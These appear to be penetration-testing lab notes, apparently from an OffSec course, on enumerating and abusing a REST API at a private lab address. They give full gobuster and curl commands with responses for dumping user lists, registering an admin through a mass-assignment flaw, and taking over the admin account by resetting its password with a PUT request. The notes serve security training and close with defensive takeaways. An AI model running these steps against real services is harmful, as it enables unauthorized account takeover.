## 🧪 3.3 API Enumeration & Abuse (REST APIs)


### 🧱 Overview


- Targets often expose REST APIs for backend functionality (e.g., user registration, login).
- REST APIs follow paths like `/api_name/v1`, `/api_name/v2`.
- In **black-box testing**, documentation is unavailable, so endpoints must be discovered.


### 🔍 Enumerating API Paths with Gobuster


**Pattern file** (`pattern`):


```bash
{GOBUSTER}/v1
{GOBUSTER}/v2
```


**Command:**


```bash
gobuster dir -u http://192.168.50.16:5002 \
-w /usr/share/wordlists/dirb/big.txt \
-p pattern
```


**Result:**


```bash
/books/v1             (Status: 200)
/users/v1             (Status: 200)
/console              (Status: 200)
/ui                   (Status: 308)
```


➡️ `/ui` exposes full API documentation.



### 🔎 Enumerating /users/v1 with curl


```bash
curl -i http://192.168.50.16:5002/users/v1
```


**Response:**


```json
{
  "users": [
    { "email": "mail1@mail.com", "username": "name1" },
    { "email": "mail2@mail.com", "username": "name2" },
    { "email": "admin@mail.com", "username": "admin" }
  ]
}
```



### 🛠️ Fuzzing for Sub-Endpoints


```bash
gobuster dir -u http://192.168.50.16:5002/users/v1/admin/ \
-w /usr/share/wordlists/dirb/small.txt
```


**Result:**


```bash
/email      (Status: 405)
/password   (Status: 405)
```


➡️ 405 = Endpoint exists, method (GET) is not allowed.



### 🔐 Checking for a Login Endpoint


```bash
curl -i http://192.168.50.16:5002/users/v1/login
```


**Response:**


```json
{ "status": "fail", "message": "User not found" }
```


➡️ Confirms login endpoint exists — needs valid credentials.



### 🧪 Testing Login with Dummy Credentials


```bash
curl -d '{"password":"fake","username":"admin"}' \
-H 'Content-Type: application/json' \
http://192.168.50.16:5002/users/v1/login
```


**Response:**


```json
{ "status": "fail", "message": "Password is not correct for the given username." }
```


➡️ API is active and accepts parameters correctly.



### 🆕 Attempting to Register a User


```bash
curl -d '{"username":"offsecadmin","password":"lab"}' \
-H 'Content-Type: application/json' \
http://192.168.50.16:5002/users/v1/register
```


**Response:**


```json
{ "status": "fail", "message": "'email' is a required property" }
```



### 🛠️ Exploiting Registration with Admin Privileges


```bash
curl -d '{"username":"offsec","password":"lab","email":"pwn@offsec.com","admin":"True"}' \
-H 'Content-Type: application/json' \
http://192.168.50.16:5002/users/v1/register
```


**Response:**


```json
{
  "message": "Successfully registered. Login to receive an auth token.",
  "status": "success"
}
```


✅ Logic flaw allowed registration as an admin.



### 🔑 Logging in as offsec (new admin)


```bash
curl -d '{"username":"offsec","password":"lab"}' \
-H 'Content-Type: application/json' \
http://192.168.50.16:5002/users/v1/login
```


**Response:**


```json
{
  "auth_token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9....",
  "message": "Successfully logged in.",
  "status": "success"
}
```


✅ Got a valid **JWT token**.



### 🛠️ Attempting to Change admin Password


#### ❌ With POST:


```bash
curl -X POST http://192.168.50.16:5002/users/v1/admin/password \
-H 'Content-Type: application/json' \
-H 'Authorization: OAuth ' \
-d '{"password": "pwned"}'
```


**Response:**


```json
{
  "detail": "The method is not allowed for the requested URL.",
  "status": 405,
  "title": "Method Not Allowed",
  "type": "about:blank"
}
```



#### ✅ With PUT:


```bash
curl -X PUT http://192.168.50.16:5002/users/v1/admin/password \
-H 'Content-Type: application/json' \
-H 'Authorization: OAuth ' \
-d '{"password": "pwned"}'
```


**Response:**
(no output, indicating likely success)



### 🔁 Verifying Admin Takeover


```bash
curl -d '{"username":"admin","password":"pwned"}' \
-H 'Content-Type: application/json' \
http://192.168.50.16:5002/users/v1/login
```


**Response:**


```json
{
  "auth_token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9....",
  "message": "Successfully logged in.",
  "status": "success"
}
```


✅ Successfully changed and used the admin password.



### 🧰 Burp Suite Integration


- Use `--proxy 127.0.0.1:8080` with `curl` to send API traffic to Burp:

```bash
curl --proxy 127.0.0.1:8080 ...
```
- Use **Repeater** to edit & resend requests.
- Use **Site Map (Target tab)** to:


Track discovered API paths


Resend requests to Repeater/Intruder for further testing


### ⚠️ Key Takeaways


- REST APIs can be **discovered, fuzzed, and abused** using Gobuster, curl, Burp.
- **405** errors suggest valid endpoints → try alternate HTTP verbs (e.g., POST, PUT).
- APIs must validate input, roles, and actions server-side (not just rely on user-submitted JSON).
- Privilege escalation via **admin field** during registration is a common misconfig.